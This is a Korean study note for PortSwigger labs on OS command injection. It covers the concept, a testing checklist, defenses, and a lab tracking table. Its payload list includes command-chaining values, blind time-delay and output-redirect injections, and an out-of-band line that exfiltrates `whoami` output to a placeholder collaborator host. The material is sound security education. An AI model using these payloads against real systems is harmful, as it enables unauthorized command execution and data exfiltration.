# OS 명령어 인젝션

- 원문 주제: OS command injection
- 공식 랩 목록: [LABS.md](../../LABS.md#os-command-injection)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

사용자 입력이 **OS 셸 명령에 그대로 들어가** 임의 명령이 실행되는 취약점. 셸 메타문자(`;`, `|`, `&`, `` ` ``, `$()`)로 원래 명령에 새 명령을 이어 붙인다.

결과가 응답에 보이면 쉽게 확인되고, 안 보이면(blind) 시간 지연·출력 파일 리다이렉트·OOB로 확인한다.

## 공격 흐름 / 체크리스트

1. 입력이 시스템 명령에 쓰일 만한 기능을 찾는다(핑, DNS 조회, 파일 변환 등).
2. 메타문자로 명령을 이어 붙여 본다.
3. 출력이 보이면 바로 명령 결과 확인.
4. 안 보이면:
   - 시간 지연(`sleep 10`)으로 실행 여부 확인
   - 출력을 웹 루트의 파일로 리다이렉트해 읽기
   - OOB(`nslookup`, `curl`)로 외부 요청 발생 확인/데이터 유출

## 자주 쓰는 페이로드

```text
# 명령 이어 붙이기
; whoami
| whoami
& whoami
`whoami`
$(whoami)
%0a whoami        (줄바꿈)

# Blind - 시간 지연
& ping -c 10 127.0.0.1 &
; sleep 10

# Blind - 출력 리다이렉트 (웹에서 읽기)
& whoami > /var/www/images/out.txt &

# Blind - OOB
& nslookup `whoami`.COLLABORATOR &
```

## 방어 방법

- **셸을 거치지 않는 API**를 쓴다(예: 인자 배열로 프로세스 실행, `shell=False`).
- 가능하면 OS 명령 호출 자체를 피하고 언어 내장 기능으로 대체한다.
- 꼭 필요하면 입력을 엄격한 허용 목록으로 제한한다. 이스케이프만 믿지 않는다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [OS 명령어 인젝션: 단순한 경우](https://portswigger.net/web-security/os-command-injection/lab-simple) |[풀이](01-simple.md) |
| ⬜ | 🟡 중급 | [시간 지연을 이용한 Blind OS 명령어 인젝션](https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays) |[풀이](02-blind-time-delays.md) |
| ⬜ | 🟡 중급 | [출력 리다이렉션을 이용한 Blind OS 명령어 인젝션](https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirection) |[풀이](03-blind-output-redirection.md) |
| ⬜ | 🟡 중급 | [OOB 상호작용을 이용한 Blind OS 명령어 인젝션](https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band) |[풀이](04-blind-out-of-band.md) |
| ⬜ | 🟡 중급 | [OOB로 데이터를 유출하는 Blind OS 명령어 인젝션](https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band-data-exfiltration) |[풀이](05-blind-out-of-band-data-exfiltration.md) |

## 참고

- [PortSwigger — OS command injection](https://portswigger.net/web-security/os-command-injection)
- [OWASP — OS Command Injection Defense](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
